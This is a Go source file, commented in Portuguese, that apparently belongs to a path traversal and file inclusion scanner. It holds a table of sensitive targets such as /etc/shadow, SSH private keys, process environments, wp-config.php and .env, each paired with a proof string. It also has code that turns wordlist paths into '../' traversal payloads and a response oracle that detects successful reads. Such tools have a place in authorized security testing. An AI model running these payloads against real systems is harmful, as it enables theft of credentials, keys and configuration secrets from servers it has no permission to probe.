package main

import (
	"bufio"
	"fmt"
	"os"
	"path/filepath"
	"strings"
)

var assinaturas = []struct{ marca, prova string }{
	{"etc/passwd", "root:x:"},
	{"etc/shadow", "root:"},
	{"etc/group", "root:x:0:"},
	{"etc/hosts", assHosts},
	{"etc/hostname", ""},
	{"etc/issue", ""},
	{"proc/self/environ", assEnviron},
	{"proc/version", "Linux version"},
	{"proc/net/tcp", "local_address"},
	{"etc/ssh/sshd_config", "Port "},
	{".ssh/id_rsa", "PRIVATE KEY"},
	{".ssh/authorized_keys", "ssh-"},
	{".bash_history", ""},
	{"win.ini", "for 16-bit app support"},
	{"system32/drivers/etc/hosts", assHosts},
	{"boot.ini", "boot loader"},
	{"wp-config.php", "DB_PASSWORD"},
	{".env", "="},
	{"web.config", "<configuration"},
}

func provaDe(caminho string) string {
	c := strings.ToLower(strings.ReplaceAll(caminho, "\\", "/"))
	for _, a := range assinaturas {
		if a.prova != "" && strings.Contains(c, a.marca) {
			return a.prova
		}
	}
	return ""
}

func lerWordlists(caminhos []string) ([]string, error) {
	visto := map[string]bool{}
	var out []string
	for _, arq := range caminhos {
		arq = strings.TrimSpace(arq)
		if arq == "" {
			continue
		}
		f, err := os.Open(arq)
		if err != nil {
			return nil, fmt.Errorf("wordlist %s: %v", arq, err)
		}
		n := 0
		sc := bufio.NewScanner(f)
		sc.Buffer(make([]byte, 0, 64*1024), 1<<20)
		for sc.Scan() {
			linha := strings.TrimRight(sc.Text(), " \t\r")
			if linha == "" || strings.HasPrefix(linha, "#") {
				continue
			}
			if visto[linha] {
				continue
			}
			visto[linha] = true
			out = append(out, linha)
			n++
		}
		f.Close()
		if err := sc.Err(); err != nil {
			return nil, fmt.Errorf("wordlist %s: %v", arq, err)
		}
		if n == 0 {
			return nil, fmt.Errorf("wordlist %s não tem nenhuma entrada aproveitável", arq)
		}
		fmt.Fprintf(os.Stderr, toolName+": %s → %d caminho(s)\n", filepath.Base(arq), n)
	}
	return out, nil
}

func payloadsDeWordlist(entradas []string, prof int) []payload {
	out := make([]payload, 0, len(entradas)*2)
	for _, e := range entradas {
		prova := provaDe(e)
		abs := ""
		if strings.HasPrefix(e, "/") {
			abs = "/"
		}
		out = append(out, payload{
			Nome: "wordlist: " + e, Valor: e, Prova: prova,
			Nota: "caminho vindo da wordlist", DaLista: true, Prefixo: abs,
		})
		if strings.HasPrefix(e, "/") && !strings.Contains(e, "..") {
			rel := strings.Repeat("../", prof) + strings.TrimPrefix(e, "/")
			out = append(out, payload{
				Nome:  fmt.Sprintf("wordlist (travessia %d): %s", prof, e),
				Valor: rel, Prova: prova, Nota: "mesmo caminho, saindo do diretório da aplicação",
				DaLista: true, Prefixo: strings.Repeat("../", prof),
			})
		}
	}
	return out
}

type oraculo struct {
	Status  int
	Tamanho int
	Amostra string
	Corpo   string
	Valido  bool
}

func (o oraculo) difere(status, tamanho int, corpo string) (bool, string) {
	if !o.Valido {
		return false, ""
	}
	if status != o.Status {
		return true, fmt.Sprintf("status %d, a base devolve %d", status, o.Status)
	}
	dif := tamanho - o.Tamanho
	if dif < 0 {
		dif = -dif
	}
	margem := o.Tamanho / 20
	if margem < 24 {
		margem = 24
	}
	if dif > margem {
		return true, fmt.Sprintf("%d bytes contra %d da base (diferença de %d)", tamanho, o.Tamanho, dif)
	}
	return false, ""
}
